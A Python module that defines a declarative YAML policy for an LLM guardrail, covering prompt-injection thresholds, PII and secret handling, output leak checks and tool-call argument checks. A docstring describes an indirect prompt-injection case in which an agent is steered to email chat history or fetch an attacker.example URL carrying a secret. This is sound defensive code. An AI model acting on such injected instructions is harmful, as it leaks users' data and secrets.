"""Declarative YAML policy: which detector does what, at which threshold.

A policy is data, not code, so security teams can tighten thresholds or switch a
detector from ``flag`` to ``block`` without a deploy. Unknown keys are rejected so a
typo in a policy file fails loudly instead of silently disabling a control.
"""
from __future__ import annotations

from pathlib import Path

import yaml
from pydantic import BaseModel, ConfigDict, Field, model_validator

from .models import Action

_DEFAULT_PII = {
    "EMAIL": Action.REDACT, "PHONE": Action.REDACT, "CREDIT_CARD": Action.REDACT, "IBAN": Action.REDACT,
    "PAN": Action.REDACT, "AADHAAR": Action.REDACT, "API_KEY": Action.BLOCK, "PRIVATE_KEY": Action.BLOCK,
}


class _Strict(BaseModel):
    model_config = ConfigDict(extra="forbid")


class Thresholds(_Strict):
    flag: float = Field(0.5, ge=0, le=1)
    block: float = Field(0.85, ge=0, le=1)

    @model_validator(mode="after")
    def _ordered(self) -> Thresholds:
        if self.flag > self.block:
            raise ValueError("flag threshold must be <= block threshold")
        return self

    def action_for(self, score: float) -> Action:
        if score >= self.block:
            return Action.BLOCK
        if score >= self.flag:
            return Action.FLAG
        return Action.ALLOW


class ScoringPolicy(_Strict):
    """combined = max(h, c) + agreement_bonus * min(h, c) * (1 - max(h, c)).

    Either layer alone can block on strong evidence; when both are moderately
    suspicious the agreement bonus pushes the score up.
    """

    agreement_bonus: float = Field(0.5, ge=0, le=1)
    use_heuristics: bool = True
    use_classifier: bool = True

    def combine(self, h: float, c: float) -> float:
        h = h if self.use_heuristics else 0.0
        c = c if self.use_classifier else 0.0
        hi, lo = max(h, c), min(h, c)
        return round(hi + self.agreement_bonus * lo * (1 - hi), 4)


class InputPolicy(_Strict):
    injection: Thresholds = Thresholds()
    # retrieved documents / tool outputs: data should never carry instructions, so be stricter
    indirect: Thresholds = Thresholds(flag=0.4, block=0.7)
    pii: dict[str, Action] = Field(default_factory=lambda: dict(_DEFAULT_PII))
    max_length: int = 20000


class OutputPolicy(_Strict):
    canary: Action = Action.BLOCK
    secrets: Action = Action.REDACT
    pii: Action = Action.REDACT
    exfil_links: Action = Action.BLOCK
    system_prompt_leak: Thresholds = Thresholds(flag=0.25, block=0.5)


class ToolCallPolicy(_Strict):
    """Checks on the *arguments* an agent passes to a tool, before the tool runs.

    A model that read an injected document can be steered into calling ``send_email`` with the
    chat history, or into fetching ``https://attacker.example/?d=<secret>``. The tool call is the
    last point where that can be stopped.
    """

    enabled: bool = True
    allow: list[str] | None = None  # tool names that may be called; None = any
    deny: list[str] = Field(default_factory=list)
    # thresholds for injection text inside string arguments (prompt-injection propagation).
    # flag is higher than for chat input: arguments are short, terse text (SQL, titles, paths)
    # on which the prose-trained n-gram classifier is noisier.
    injection: Thresholds = Thresholds(flag=0.6, block=0.85)
    secrets: Action = Action.BLOCK  # API keys / private keys in arguments
    pii: Action = Action.FLAG  # e-mail, phone, card ... (often legitimate: send_email(to=...))
    url_allowlist: list[str] = Field(default_factory=list)  # domains; subdomains match. Empty = no allowlist
    unlisted_url: Action = Action.BLOCK  # URL host not on a non-empty allowlist
    url_exfil: Action = Action.BLOCK  # URL whose query string carries a secret, PII or a long encoded blob
    max_depth: int = Field(8, ge=1, le=64)
    max_strings: int = Field(256, ge=1, le=10000)

    @model_validator(mode="after")
    def _no_redact(self) -> ToolCallPolicy:
        # arguments are passed to the tool unchanged, so "redact" would silently behave like "allow"
        for name in ("secrets", "pii", "unlisted_url", "url_exfil"):
            if getattr(self, name) == Action.REDACT:
                raise ValueError(f"tools.{name}: 'redact' is not supported for tool calls; use allow, flag or block")
        return self


class JudgePolicy(_Strict):
    enabled: bool = False
    # only spend an LLM call when the cheap layers are uncertain
    escalate_min: float = 0.35
    escalate_max: float = 0.9
    weight: float = 0.5


class Policy(_Strict):
    name: str = "default"
    version: int = 1
    scoring: ScoringPolicy = ScoringPolicy()
    input: InputPolicy = InputPolicy()
    output: OutputPolicy = OutputPolicy()
    tools: ToolCallPolicy = ToolCallPolicy()
    judge: JudgePolicy = JudgePolicy()

    @classmethod
    def from_yaml(cls, path: str | Path) -> Policy:
        data = yaml.safe_load(Path(path).read_text(encoding="utf-8")) or {}
        return cls.model_validate(data)

    @classmethod
    def from_dict(cls, data: dict) -> Policy:
        return cls.model_validate(data)

    def to_yaml(self) -> str:
        return yaml.safe_dump(self.model_dump(mode="json"), sort_keys=False)
